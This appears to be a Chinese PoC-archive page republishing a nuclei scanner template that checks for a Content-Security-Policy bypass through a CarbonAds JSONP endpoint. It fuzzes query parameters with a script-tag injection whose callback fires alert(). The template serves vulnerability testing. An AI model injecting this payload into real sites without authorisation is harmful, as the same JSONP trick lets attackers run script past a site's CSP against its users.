---
title: 'carbonads-srv-csp-bypass: Content-Security-Policy Bypass - CarbonAds SRV'
cve: ''
severity: 中危
type: ''
vendor: ''
product: carbonads-srv-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/carbonads-srv-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/S0MbhisPGMFFsW3IzKdYFZE_AXn4bvCyF_JUe4lmSgFQxYFfVnNtmzwMXB1ftFAN7cyeJTTiHJ0JmB8LsDgPY4wQTDtiHNAKjK8ZWzZNfSwn6D7OqolhVhBz
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# carbonads-srv-csp-bypass: Content-Security-Policy Bypass - CarbonAds SRV

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S0MbhisPGMFFsW3IzKdYFZE_AXn4bvCyF_JUe4lmSgFQxYFfVnNtmzwMXB1ftFAN7cyeJTTiHJ0JmB8LsDgPY4wQTDtiHNAKjK8ZWzZNfSwn6D7OqolhVhBz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：carbonads-srv-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: carbonads-srv-csp-bypass

info:
  name: Content-Security-Policy Bypass - CarbonAds SRV
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,carbonads-srv,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "carbonads.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: carbonads_srv_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://srv.carbonads.net/ads/x.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "carbonads_srv_csp_xss == true"
# digest: 4a0a004730450220363383ebf8c5980e6ed83ff0c3bf84197ed95b798fefa412cb12fb858f247894022100b8bd01b6cbaafdd1f192acc0a202b789f3f2b020ebcf94d9f4ceb4eab8f9dce6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_carbonads-srv-csp-bypass-content-security-policy-bypass-carbonads-srv.yaml`](../../pocs/2025/2025_carbonads-srv-csp-bypass-content-security-policy-bypass-carbonads-srv.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/carbonads-srv-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
